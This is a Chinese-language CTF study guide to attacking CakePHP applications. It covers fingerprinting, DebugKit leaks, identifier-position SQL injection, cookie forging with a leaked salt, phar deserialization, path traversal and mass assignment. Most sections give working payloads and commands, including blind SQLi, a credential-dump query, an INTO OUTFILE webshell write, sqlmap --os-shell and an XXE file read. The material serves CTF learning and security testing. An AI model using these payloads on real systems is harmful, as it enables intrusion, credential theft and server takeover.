---
title: 'CTF Web - CakePHP 框架漏洞与利用'
categories: ["web"]
topics:
  - '路由约定与控制器/动作定位（DashedRoute、prefix、named 参数的版本差异）'
  - 'CVE-2021-29450：标识符位置 SQL 注入的判据与可利用入口'
  - 'DebugKit 面板暴露与 tmp/cache 残留数据的读取'
  - 'EncryptedCookieMiddleware、phar 反序列化与 __PHP_Incomplete_Class'
  - '模板名注入、element() 路径穿越与视图转义差异'
  - 'mass assignment 与 SecurityComponent/CsrfMiddleware 的绕过面'
signals:
  - "'Set-Cookie: CAKEPHP=...（默认 Session cookie 名，32 位十六进制）'"
  - 'URL 形如 /users/view/3 或 /admin/posts/index/page:2'
  - '异常页出现 Cake\Error\ExceptionRenderer 与 /vendor/cakephp/cakephp/src/ 堆栈'
  - '/webroot/css/cake.generic.css 或 /img/cake.icon.png 返回 200'
  - 'HTML 末尾加载 /debug_kit/js/toolbar.js，或存在 __debug_kit 相关 Cookie'
  - '表单隐藏域 _csrfToken，或 3.x 风格的 _Token[fields]/_Token[unlocked]'
load_when: '目标出现上述信号、需要判断利用路线时加载本文'
---

# CTF Web - CakePHP 框架漏洞与利用

> **适用版本**：CakePHP 2.x 尾部、3.5–3.10、4.0–4.5；PHP 7.2–8.3。DebugKit 3.x 与 4.x 的路由前缀与缓存引擎不同，涉及处单独标注
> **最后更新**：2026-12-13
> **覆盖**：路由与入口定位、标识符位置 SQL 注入、DebugKit 泄露、加密 Cookie 与 phar 反序列化、模板包含、mass assignment
> **参考**：CakePHP Book 4.x、CakePHP API Reference、cakephp/cakephp、cakephp/debug_kit、OWASP Cheat Sheet Series

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

CakePHP 的指纹强于大多数 PHP 框架：默认会话 Cookie 名、静态资源路径、异常页堆栈三者几乎不会同时被改写。先确认「是不是 CakePHP」，再确认「debug 开不开」，这两步决定后面 80% 的路线。

### 判读（看到 X 说明 Y）

- 看到 `Set-Cookie: CAKEPHP=xxxxxxxx`（32 位十六进制）说明默认 `Session.cookie` 名未改，框架版本大概率 3.x/4.x；2.x 同样使用 `CAKEPHP`，靠后续特征区分。
- 看到 URL 形如 `/users/view/3`、`/posts/index/page:2/sort:title`，说明走 `$routes->fallbacks('DashedRoute')` 默认路由；`page:2` 是 3.x 的 named parameter，**4.x 已移除该语法**，出现即为 3.x 或自写路由。
- 看到 `page:2` 被正常解析而不是 404，说明路由开了 `Router::parseExtensions()` 之外的 named 参数支持，控制器的 `$request->getParam('named')` 会拿到键值，是天然的注入入口。
- 异常页出现 `Cake\Error\ExceptionRenderer`、`Cake\Controller\Exception\MissingActionException`、`/vendor/cakephp/cakephp/src/Controller/Controller.php` 这类堆栈，说明 `debug=true` 且 `ErrorHandlerMiddleware` 未替换。
- 看到 `Cake\Datasource\Exception\MissingDatasourceConfigException` 或带 `SQLSTATE` 的 `QueryException` 且页面回显完整 SQL，说明数据库异常未被自定义 `AppExceptionRenderer` 捕获，可用来做字段名探针。
- 看到 `/webroot/css/cake.generic.css`、`/webroot/img/cake.icon.png`、`/favicon.ico` 返回 200，说明 `webroot` 未裁剪，同时可确认站点根与 `webroot` 同层，`/config/`、`/tmp/` 也可能直接可达。
- 看到 HTML 末尾 `<script src="/debug_kit/js/toolbar.js">`、`__debug_kit` Cookie 或 `/debug_kit/toolbar/<id>` 返回 200，说明 DebugKit 已挂载且 debug 为真，这是最高优先级的入口。
- 看到表单同时带隐藏域 `_csrfToken` 与 Cookie `csrfToken`，说明 4.x 的 `CsrfMiddleware` 生效；若只有 `_Token[fields]`、`_Token[unlocked]`、`_Token[debug]` 三件套，说明是 3.x 的 `SecurityComponent`。
- 看到 302 跳转到 `/users/login?redirect=%2Fadmin`，说明 `AuthComponent`/`Authentication` 插件在用，未登录时所有动作都会跳登录页，注入点必须找匿名可达的动作。
- 看到 `X-Powered-By: PHP/7.4.x` 且响应头无其他框架痕迹，需要靠 Cookie 名与错误页确认，不要仅凭 `Server: nginx` 下结论。

### 决策（看到 X → 下一步做什么）

- DebugKit 可达 → 先拉 `/debug_kit/panels/view/<id>` 拿 `SqlLogPanel` 的完整语句与 `EnvironmentPanel` 的 `$_SERVER`/`$_ENV`，直接得到数据库口令与 `Security.salt`，再决定是否还要注入。
- debug 开且 SQL 报错回显 → 优先测**标识符位置**（`order`、`sort`、`fields`、`group`、数组键），而不是 `WHERE` 值位置；CakePHP 的值位置默认已参数化。
- 存在上传/文件写入且存在对用户可控路径的 `file_exists`/`filesize`/`getimagesize` → 走 `phar://` 反序列化，链来自 `composer.json` 里的第三方库而非框架本身。
- 表单无 CSRF 校验且接收数组体 → 直接尝试 mass assignment（`User[is_admin]=1`、`_accessible`、`role=admin`），再看 `newEntity` 是否白名单。
- 有 `element()`/`fetch()` 的模板名参数、或 `/pages/display?page=...` 之类把参数拼进模板路径 → 走本地文件包含，目标是把上传的 `.php` 或日志包含进来。
- 全站仅登录页可达 → 先爆破 `users/login` + `/admin/users/login`，弱口令命中后用管理员动作找上传点；无弱口令则回到 DebugKit 与 `.env` 泄露。
- 无 debug、无 DebugKit、无注入回显 → 转做版本比对（异常页版本串、`composer.lock` 是否可达），命中 CVE-2021-29450 影响区间再构造时间盲注。

### 补测清单（按序执行，命中即止）

1. `curl -sI https://target/` 与 `curl -s https://target/webroot/css/cake.generic.css -o /dev/null -w '%{http_code}'`。
2. `curl -s https://target/users/login | head -50`，看 `_csrfToken`、页面 title、`cake.generic.css` 引用。
3. `curl -s https://target/debug_kit/toolbar`、`curl -s https://target/debug_kit/panels/view/1`。
4. 触发异常：`curl -s 'https://target/users/view/notanint'`、`curl -s 'https://target/posts/index?sort[]=1'`。
5. `curl -s https://target/config/app.php`、`/config/app_local.php`、`/config/.env`、`/.env`。
6. `curl -s https://target/composer.json`、`/composer.lock`、`/vendor/autoload.php`。
7. `curl -s -X OPTIONS https://target/ -i`，记录 `Allow` 与 `X-Powered-By`，判断是否有中间件改写。

## 核心知识点

### 请求生命周期与路由定位

- 入口固定为 `webroot/index.php`：`require dirname(__DIR__) . '/config/bootstrap.php'` → `$server->run()`，随后中间件队列依次执行，4.x 默认含 `ErrorHandlerMiddleware`、`CsrfProtectionMiddleware`（4.0–4.2）或 `CsrfMiddleware`（4.3+）、`RoutingMiddleware`、`BodyParserMiddleware`、`SessionMiddleware`。
- `DashedRoute` 把 URL 的 `-` 转驼峰：`/blog-posts/view/1` → `BlogPostsController::view(1)`；类文件 `src/Controller/BlogPostsController.php`。
- 前缀路由 `$routes->prefix('Admin')` 生成 `/admin/...`，类名为 `App\Controller\Admin\UsersController`；找不到 `/admin` 时试 `/Admin`、`/manage`、`/backend`。
- 动作可见性：`Controller::isAction()` 要求方法存在、`public`、且**不以 `_` 开头**；`protected`/`private` 方法与 `_` 前缀方法不可路由，但可通过 `$this->request->getParam('action')` 影响内部调用。
- 4.x 请求数据统一走 `$this->request->getData('User.name')`，支持点路径；`BodyParserMiddleware` 只对 `Content-Type: application/json` 生效，否则 `getData()` 返回空数组——这是 JSON 注入点常见的「打了没反应」原因。
- 3.x 仍是 `$this->request->data['User']['name']`；2.x 为 `$this->data`。
- 视图层路径：4.x `templates/<Controller>/<action>.php`，3.x `src/Template/<Controller>/<action>.ctp`，2.x `.ctp`；`templates/element/` 下是元素片段。
- `Router::parseExtensions('json')` 后 `/posts/index.json` 走 JSON 视图，返回值可能绕过模板转义直接输出。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 默认路由 | `/x/y/z` 返回 200/500 而非 404 | 按 `controller/action/arg` 拆解，爆破 `x` |
| named 参数 | `page:2` 生效 | 视为 3.x，测 `sort:`/`fields:` 注入 |
| 前缀路由 | `/admin/...` 返回登录页而非 404 | 换 `Admin` 大小写与 `/manage` |
| REST 扩展 | `.json` 后缀返回 JSON | 直接读结构化错误与数据 |

### CVE-2021-29450：标识符位置的 SQL 注入

- 关键认知：CakePHP 的 `Query` 对**值**使用 PDO 占位符，对**标识符**（字段名、表别名、排序方向、`GROUP BY` 表达式）走字符串拼接，漏洞在后者。
- 受影响区间：3.x < 3.9.9、4.x < 4.2.10（2021-04 安全版本修复）。同一时期应用层自行拼接的 `order()` 调用不受框架补丁保护。
- 危险写法（应用侧）：`$query->order([$this->request->getQuery('sort') => 'ASC'])`、`->select([$request->getQuery('fields')])`、`->group($request->getQuery('group'))`、`(new QueryExpression())->add($userInput, $type)`。
- 安全写法对照：`->where(['Users.name' => $value])`、`->order(['Users.created' => 'DESC'])`、`->select(['id', 'name'])`，标识符为字面量。
- 探测顺序：先 `sort=` 追加逗号看是否 500（`Unknown column`），再 `sort=(select 1)` 看列数报错，再上时间盲注。
- 时间盲注（MySQL）：`sort=id,(select 1 from (select(sleep(3)))x)`，响应时间从 0.2s 抬到 3.2s 即为命中；PostgreSQL 换 `pg_sleep(3)`。
- 布尔盲注（不依赖报错）：`sort=id desc,(select 1 from users where username='admin' and substr(password,1,1)='a')`，观察首行顺序变化。
- 数据外带（有回显列时）：`fields=id,(select group_concat(table_name) from information_schema.tables where table_schema=database())`。
- 数组键注入：`?sort[key]=value` 进入 `Hash::sort()` 或 `order()` 的关联数组分支，键名直接成为 `ORDER BY` 片段。
- 版本补丁只修核心，`AppController::index()` 里手写的 `$this->paginate($query, ['order' => $request->getQuery('order')])` 仍可注入——这是 CTF 里最常见的真实入口。

```php
// 目标代码的典型漏洞形态：$sort 来自 query string
$query = $this->Users->find()
    ->select($this->request->getQuery('fields', ['id', 'username']))
    ->order([$this->request->getQuery('sort', 'id') => 'ASC']);
// 利用：?sort=id,(select(sleep(4)))x&fields=id,username
```

### DebugKit 面板暴露

- 安装条件：`composer require --dev cakephp/debug_kit`，`Application::bootstrap()` 内 `$this->addPlugin('DebugKit')`；插件在 `debug=false` 时自动关闭。
- 数据留存：每个请求的面板数据序列化后写入 `DebugKit` 缓存配置，默认落在 `tmp/cache/debug_kit/<uuid>`；工具栏 HTML 通过 `/debug_kit/toolbar/<id>` 注入。
- `/debug_kit/panels/view/<id>` 返回独立 HTML 面板，`id` 是 36 位 UUID；该路由历史上**不做来源 IP 校验**，只要知道/猜到 UUID 即可读。
- 高价值面板：`SqlLogPanel`（完整 SQL + 绑定参数 + 执行耗时）、`SessionPanel`（会话内容）、`RequestPanel`（Cookie、Header、`$_GET`）、`EnvironmentPanel`（`$_SERVER`、`$_ENV`，含 `DATABASE_URL`、`SECURITY_SALT`）。
- UUID 获取：工具栏 HTML 里 `DebugKit.toolbar = {"url":"/debug_kit/toolbar/<uuid>"}`；`tmp/cache/debug_kit/` 目录可列时直接枚举。
- 权限绕过：`Configure::write('DebugKit.forceEnable', true)` 可在生产打开；容器镜像里残留 `debug_kit` 目录时，即使插件已卸载，缓存文件仍可被 `panels/view` 命中（若路由缓存未清）。
- 判据：`curl -s https://target/debug_kit/toolbar` 返回 200 且 body 含 `toolbar.js` 即确认；返回 404 时试 `/debug-kit/toolbar`（部分版本路由风格为连字符）。

```bash
# 抓 UUID 再拉面板
curl -s https://target/users/login | grep -o 'toolbar/[0-9a-f-]\{36\}' | head -1
curl -s https://target/debug_kit/panels/view/00000000-0000-0000-0000-000000000000 | head -80
```

### 加密 Cookie 与 phar 反序列化

- `EncryptedCookieMiddleware`（3.6+ 引入，4.x 沿用）用 `Security::encrypt()` 加密 Cookie：AES-256-CBC + HMAC-SHA256，密钥来自 `Configure::read('Security.salt')`（4.x 在 `config/app.php` 的 `'salt'`，默认 `env('SECURITY_SALT')`）。
- 解密后的明文若为 `serialize()` 结果，中间件会 `unserialize()`；拿到 salt 即可离线构造任意 Cookie → 反序列化对象注入。
- `Security::encrypt($text, $key)` 的密文格式为 `base64(hmac . iv . ciphertext)`，可用 PHP 一行复现：`Security::encrypt(serialize($obj), Configure::read('Security.salt'))`。
- `__PHP_Incomplete_Class` 出现说明反序列化点存在但目标类不在 autoload 中：`var_dump` 会给出原类名，等于免费拿到可用 gadget 的类名列表。
- phar 触发面：`file_exists()`、`filesize()`、`getimagesize()`、`md5_file()`、`file_get_contents()` 作用于 `phar://` 路径时解析 metadata 并反序列化；PHP < 8.0 不需要 `phar.readonly=0` 即可触发，生成才需要。
- 生成脚本核心：`$p = new Phar('/tmp/a.phar'); $p->startBuffering(); $p->addFromString('x.txt','x'); $p->setStub("<?php __HALT_COMPILER(); ?>"); $p->setMetadata($obj); $p->stopBuffering();`。
- 链来源：CakePHP 核心没有公开的稳定 POP 链，实战链几乎都来自 `composer.json` 里的 `guzzlehttp/guzzle`、`monolog/monolog`、`symfony/*` 或应用自定义类；先读 `composer.lock` 再选链。
- 传参限制：`unserialize($s, ['allowed_classes' => false])` 会把一切变成 `__PHP_Incomplete_Class`，此时只剩 `__wakeup`/`__destruct` 不可用，需换注入点。

```php
// 生成带 metadata 的 phar（php -d phar.readonly=0 gen.php）
$phar = new Phar('/tmp/evil.phar');
$phar->startBuffering();
$phar->addFromString('a.txt', 'a');
$phar->setStub("GIF89a<?php __HALT_COMPILER(); ?>");
$phar->setMetadata(new App\Job\Cleanup('id')); // 目标存在的类
$phar->stopBuffering();
// 上传后触发：file_exists('phar:///var/www/uploads/evil.phar/a.txt')
```

### 模板名注入与视图转义

- CakePHP 模板是原生 PHP，`<?= $var ?>` **不转义**，`<?= h($var) ?>` 才转到 `htmlspecialchars($var, ENT_QUOTES)`；审计时先搜模板里的裸 `<?= $`。
- `$this->element($name)` 拼 `templates/element/<name>.php`；`$name` 可控且含 `../` 时可跳出目录，3.x 对 `..` 无校验，4.x 的 `Element::_getElementFileName()` 加了 `preg_match('/\.\./')` 拦截。
- `$this->fetch('content')`、`$this->extend('layout')`、`$this->assign('block')` 同样拼路径；`fetch()` 的块名来自 `ViewBuilder::setLayout()` 或控制器 `$this->viewBuilder()->setTemplate()`。
- LFI 目标顺序：先包含上传的 `.php`/`.jpg`（若 `allow_url_include=On` 则直接 `data://`），再包含 `tmp/cache/` 下的视图缓存（内容可控），最后考虑日志投毒。
- `FormHelper::control('x', ['escape' => false])`、`HtmlHelper::link($t, $url, ['escape' => false])` 是明确的 XSS 开关，出现即记录。
- `Xml::build()` 在 3.x 早期未禁外部实体，`<!ENTITY xxe SYSTEM "file:///etc/passwd">` 可读文件；4.x 默认 `LIBXML_NONET` 且 `libxml_disable_entity_loader(true)`（PHP 8 起默认禁用）。
- 视图缓存写入 `tmp/cache/views/`，文件名是模板路径的 hash，内容为编译后的 PHP；若上传能控制该目录，二次包含即可执行。

### mass assignment 与 CSRF 校验面

- `newEntity($data)`/`patchEntity($entity, $data)` 只写实体上 `protected $_accessible = ['*' => true]` 的字段；默认脚手架是 `'*' => true`，等于全字段可写。
- 显式禁止写法：`$_accessible = ['id' => false, 'is_admin' => false, '*' => true]`，或调用处 `newEntity($data, ['accessibleFields' => ['is_admin' => false]])`。
- 绕过技巧：`$entity->set($data, ['guard' => false])` 跳过 `_accessible`；`patchEntity($e, $d, ['associated' => ['Tags']])` 放开关联写入；`$data['_accessible']` 无法覆盖类属性，别浪费时间。
- 典型 payload：`User[is_admin]=1`、`User[role]=admin`、`user[password]=x`；嵌套关联试 `User[profile][is_staff]=1`。
- 4.x CSRF：`CsrfMiddleware` 校验 `X-CSRF-Token` 头、`_csrfToken` 字段或 `csrfToken` Cookie 三者之一；`CsrfProtectionMiddleware` 是其前身，逻辑相同。
- 3.x CSRF：`SecurityComponent` 用 `_Token` 三件套（`fields` 的 sha1、`unlocked` 的动作串、`debug` 的 token），`$this->Security->unlockedActions = ['index']` 里的动作**完全不校验**。
- `SecurityComponent::requireSecure()` 会强制 HTTPS 并把 HTTP 请求 301，判定为「明明 POST 有参却 302」时先看是不是这个。
- 会话固定：4.x `Session.use_strict_mode` 默认 `false`，攻击者先拿一个 session id 让受害者登录即可劫持；CTF 里常与「CSRF token 与 session 绑定」配合，先固定再预测 token。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 注册/资料更新 | 提交额外字段无 400 | 试 `is_admin=1`，看回显或后续权限 |
| 3.x 表单 | 存在 `_Token[unlocked]` | 把目标 action 猜进 unlocked，或直接去掉 token 看是否 400 |
| 4.x 表单 | 只校验 `_csrfToken` | 跨站请求不带 token，若仍 200 则中间件被 `skipCheck` 关闭 |

## 攻击链与解题流程

### Step 1 指纹与版本收敛

**目的**：在不触发告警的前提下确认 CakePHP 大版本与 debug 状态，决定后续走注入还是走 DebugKit。
**命令**：
```bash
curl -sI https://target/ | tee h.txt
curl -s https://target/users/login -o login.html -w '%{http_code}\n'
curl -s -o /dev/null -w '%{http_code}\n' https://target/webroot/css/cake.generic.css
grep -oE 'CAKEPHP|_csrfToken|_Token\[fields\]|debug_kit|cake\.generic' login.html h.txt
```
**失败分支**：`/users/login` 404 时用 `/login`、`/admin/login`、`/auth/login` 逐个试；静态资源全 404 说明 `webroot` 被裁剪，改用异常页版本串（`CakePHP v4.2.9`）判断。

### Step 2 打开信息面（debug / DebugKit / 配置残留）

**目的**：把「有没有回显」这件事先确定，避免在无回显环境里做盲注浪费轮次。
**命令**：
```bash
for p in /debug_kit/toolbar /debug_kit/panels/view/1 /config/app.php /config/app_local.php /.env /composer.lock; do
  printf '%s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' https://target$p)" "$p"
done
```
**失败分支**：全 403/404 时转 Step 3；`/config/app.php` 返回空但 200 说明被 PHP 执行（返回无输出），改试 `app.php.bak`、`app_local.php~`、`/config/app_local.php.swp`、`/.env.example`。

### Step 3 定位可注入的标识符位置

**目的**：找到匿名可达、把用户输入送进 `order/select/group` 的动作，且该位置有回显或时间差。
**命令**：
```bash
curl -s 'https://target/posts/index?sort=id,(select(sleep(3)))x' -o /dev/null -w 'time=%{time_total}\n'
curl -s 'https://target/posts/index?sort=id,unknowncol' | grep -oiE 'unknown column|SQLSTATE\[[0-9A-Z]+\]'
curl -s 'https://target/posts/index?fields=id,(select%201)' | grep -oiE 'operand should contain|column count'
```
**失败分支**：参数无效果时改测数组形态 `sort[key]=`、POST body、`page:2` named 参数；仍无效则说明应用做了白名单，回 Step 2 从 DebugKit 的 `SqlLogPanel` 反查真实参数名。

### Step 4 取凭据或直接落点

**目的**：用注入或 DebugKit 拿到管理员口令哈希 / `Security.salt` / 数据库口令，换会话或换密钥。
**命令**：
```bash
# 有回显：拖库
curl -s 'https://target/posts/index?fields=id,(select(group_concat(username,0x3a,password)separator(0x7c))from%20users)'
# 有 salt：伪造加密 Cookie（本地 PHP）
php -r 'require "vendor/autoload.php"; echo Cake\Utility\Security::encrypt(serialize(["User"=>["id"=>1,"role"=>"admin"]]), "LEAKED_SALT");'
```
**失败分支**：只能读到哈希时走 `john --format=bcrypt`/`hashcat -m 3200`；bcrypt 破不动则用 salt 伪造会话，若会话存库（`DatabaseSession`）则回到 SQLi 写 `sessions` 表插入固定 id 的序列化会话。

### Step 5 落点验证与最小化证据

**目的**：把「能读」升级为「能写/能执行」，并留下可复现的最小证据（flag、命令输出、可回读的文件）。
**命令**：
```bash
curl -s 'https://target/posts/index?fields=id,(select(0x3c3f70687020706870696e666f28293b3f3e))' > /dev/null
curl -s 'https://target/posts/index?sort=id,(select(1)from(select(1))x)into%20outfile%20%27/var/www/html/s.php%27'
curl -s https://target/s.php | head -5
```
**失败分支**：`secure_file_priv` 非空或 `FILE` 权限缺失时改走 `phar://` 写日志、`element()` 包含上传文件、DebugKit 里的 `Cache` 面板改配置；容器内无写权限则退回读 flag（`/flag`、`/flag.txt`、环境变量 `FLAG`）。

## 常见变体与绕过

- **版本降级绕过**：4.x 移除 named 参数后应用常自己解析 `page:2` 再喂 `order()`；判据是 `page:2` 仍生效但框架版本串为 4.x，此时注入点更可能被漏掉。
- **`order` 白名单残缺**：只校验 `in_array($sort, ['id','name'])` 却把方向参数放行；判据是 `sort=id&direction=(select 1)` 报错而 `direction=asc` 正常。
- **数组键穿越**：`sort[]=` 进入 `Hash::sort()` 的 `$path` 参数；判据是传数组时 500 且堆栈出现 `Hash::sort`。
- **DebugKit 改名绕过**：插件被重命名为 `Dbg` 后路由变为 `/dbg/toolbar`；判据是 `/debug_kit/*` 404 但 `tmp/cache/debug_kit/` 目录可列。
- **加密 Cookie 密钥复用**：`Security.salt` 与应用签名密钥相同；判据是伪造 Cookie 后 `Auth` 直接认账且无需数据库会话。
- **`__PHP_Incomplete_Class` 判类**：反序列化点存在但目标类未加载；判据是页面回显 `__PHP_Incomplete_Class Object ( [__PHP_Incomplete_Class_Name] => App\Model\Entity\User )`。
- **phar 后缀伪装**：`phar://` 只认文件头，不认扩展名；判据是上传 `x.jpg` 后 `getimagesize('phar://.../x.jpg')` 触发反序列化。
- **视图缓存包含**：上传内容进 `tmp/cache/views/` 后由 `element()` 包含；判据是错误页出现 `include(): Failed opening '/app/tmp/cache/views/...'`。
- **CSRF 豁免接口**：`unlockedActions` 或 `CsrfMiddleware::skipCheck()` 让某个 JSON 接口免校验；判据是不带 token 的 POST 返回 200 而其他接口 400。
- **mass assignment 关联写入**：`patchEntity` 放开 `associated`；判据是提交 `User[roles][_ids][]=1` 后用户获得角色。
- **错误处理器替换**：自定义 `AppExceptionRenderer` 只在 `debug=false` 生效，异常页变成静态 500；判据是同一路径在 `Accept: application/json` 下才吐堆栈。

## 工具与脚本模板

- `curl -s -i https://target/`：取 `Set-Cookie: CAKEPHP=`、`X-Powered-By`，一次请求完成框架判定。
- `curl -s 'https://target/x/y' -o /dev/null -w '%{http_code} %{time_total}'`：批量探测动作是否存在，并顺带记录时间差用于盲注。
- `sqlmap -u 'https://target/posts/index?sort=1' --batch --dbms=mysql --technique=T --time-sec=3`：标识符位置注入需要 `--technique=T/B`，默认 `BEUSTQ` 会在值位置乱试。
- `sqlmap -u ... --os-shell`：仅在数据库账号有 `FILE` 且 `secure_file_priv` 为空时可用，先跑 `--privileges`。
- `ffuf -u https://target/FUZZ -w controllers.txt -mc 200,302,500`：按 `controller/action` 字典爆破动作。
- `ffuf -u https://target/FUZZ -w paths.txt -mc 200 -fs 0`：爆破 `config/`、`tmp/`、`webroot/` 残留文件。
- `gobuster dir -u https://target -w /usr/share/seclists/Discovery/Web-Content/raft-small-files.txt -x php,bak,swp,old`：找配置备份。
- `php -r 'require "vendor/autoload.php"; var_dump(Cake\Utility\Security::decrypt($c, $salt));'`：本地解加密 Cookie（拿到 salt 后）。
- `phpggc` 对 CakePHP 支持有限，先用 `php -r 'print_r(get_declared_classes());'` 或 `composer.lock` 确认可用的 gadget 来源。
- `phar.readonly=0 php gen.php`：生成 phar；`readonly` 默认 `On`，不改 ini 会抛 `Cannot create phar`。
- `docker run --rm -v $PWD:/app composer:2 show --locked`：离线看目标依赖版本，决定 phar 链。
- `grep -rn "->order(\|->select(\|->group(" app/src`：本地审计时最快的注入点定位命令。

最小验证脚本（依赖 `requests`，只做只读探测）：

```python
import re, sys, time, requests
B = sys.argv[1].rstrip('/')
s = requests.Session()
s.headers['User-Agent'] = 'Mozilla/5.0'
r = s.get(f'{B}/users/login', timeout=10)
print('login', r.status_code, 'cookie', list(s.cookies.keys()))
print('csrf', bool(re.search(r'_csrfToken|_Token\[fields\]', r.text)),
      'cake', 'cake.generic' in r.text)
for p in ('/debug_kit/toolbar', '/config/app_local.php', '/composer.lock'):
    rr = s.get(B + p, timeout=10, allow_redirects=False)
    print(p, rr.status_code, len(rr.content))
probe = f'{B}/posts/index'
for payload, tag in (('id,unknowncol', 'err'), ('id,(select(sleep(3)))x', 'time')):
    t0 = time.time()
    rr = s.get(probe, params={'sort': payload}, timeout=15)
    print(tag, rr.status_code, round(time.time() - t0, 2),
          'SQLSTATE' in rr.text)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 传 JSON 体但 `getData()` 为空 | 缺 `Content-Type: application/json`，`BodyParserMiddleware` 未触发 | 显式加头；或改表单编码 `application/x-www-form-urlencoded` |
| `sort=` 注入无任何反应 | 应用对 `sort` 做了白名单，或值进入了 PDO 值位置 | 换 `fields`/`group`/`direction`/数组键，或回 DebugKit 查真实参数名 |
| `page:2` 在 4.x 上 404 | 4.x 移除了 named 参数 | 视为自写路由，去 `config/routes.php` 找 `:page` 自定义规则 |
| `/debug_kit/*` 全 404 | 插件未装、debug=false 或路由前缀被改 | 查 `tmp/cache/debug_kit/`、试 `/debug-kit/`、试 `forceEnable` 后的响应差异 |
| 加密 Cookie 改成明文后直接被丢弃 | `EncryptedCookieMiddleware` 解密失败即 unset | 必须用真实 salt 加密；salt 在 `config/app.php` 的 `'salt'` |
| phar 生成失败 `Cannot create phar` | `phar.readonly=1` | `php -d phar.readonly=0 gen.php` |
| 用 `sqlmap` 默认参数打不动 | 默认技术在值位置，标识符位置需要 `T`/`B` | `--technique=TB --time-sec=3`，并指定 `--dbms` |
| 上传 `.php` 后访问返回源码 | `webroot` 与上传目录不同，或 PHP handler 未覆盖该目录 | 找 `webroot/` 下可写目录，或改走 `element()` 包含 |

- 验证：`sort=id,unknowncol` 返回含 `Unknown column 'unknowncol'` 才算证明标识符进入 SQL，而不是被全量转义。
- 验证：`sort=id,(select(sleep(3)))x` 的 `time_total` 稳定 ≥3.0s 且重复三次一致，才算时间盲注成立。
- 验证：`/debug_kit/panels/view/<uuid>` 返回 HTML 且含 `SELECT` 明文，才算 DebugKit 真可读，而不是命中缓存页。
- 验证：伪造的加密 Cookie 在**新会话**中仍返回 200 且带登录态，才算 salt 复用成立（旧会话可能因缓存误判）。
- 验证：写入的 `s.php` 用 `curl` 回读得到预期输出，才算落点成功；仅 200 不算，可能是 404 页面伪装。

## 进阶方向

- 4.x 的 `CsrfMiddleware` 与 `Session` 的 token 生成顺序：构造「先固定 session 再取 token」的时序实验，验证 token 是否可预测。
- `QueryExpression::add()` 的 `$type` 参数在 4.2 之后是否被强制白名单：对比 4.2.9 与 4.2.10 的 `src/Database/Expression/QueryExpression.php` 差异，定位补丁边界。
- `Element::_getElementFileName()` 的 `..` 拦截能否用 `....//`、`%2e%2e%2f` 绕过：在 4.3/4.4 上做矩阵测试。
- DebugKit 的缓存引擎从 `FileEngine` 换成 `RedisEngine` 后，`panels/view` 的 id 是否仍可枚举：搭本地环境打点验证。
- `EncryptedCookieMiddleware` 的 HMAC 是否覆盖 IV：尝试篡改 IV 做 padding oracle，确认是否 4.x 已修。
- PHP 8.0+ 的 phar metadata 反序列化在 `filesize()` 等函数上的触发面是否收窄：写最小复现脚本对比 7.4/8.1/8.2。
- 自写路由把 `/{controller}` 直接映射到类名时的任意类实例化：验证 `Cake\Controller\ErrorController` 等内置类能否被拉成 gadget 入口。

## 参考来源

- CakePHP 官方文档（4.x Book）：https://book.cakephp.org/4/en/ （访问于 2026-12-13）
- CakePHP 4.x Query Builder 文档：https://book.cakephp.org/4/en/orm/query-builder.html （访问于 2026-12-13）
- CakePHP 4.x Controllers 文档：https://book.cakephp.org/4/en/controllers.html （访问于 2026-12-13）
- CakePHP 源码仓库：https://github.com/cakephp/cakephp （访问于 2026-12-13）
- DebugKit 仓库：https://github.com/cakephp/debug_kit （访问于 2026-12-13）
- CakePHP 安全公告列表：https://github.com/cakephp/cakephp/security/advisories （访问于 2026-12-13）
- PHP Phar 扩展手册：https://www.php.net/manual/en/book.phar.php （访问于 2026-12-13）
- OWASP SQL 注入防护速查表：https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html （访问于 2026-12-13）
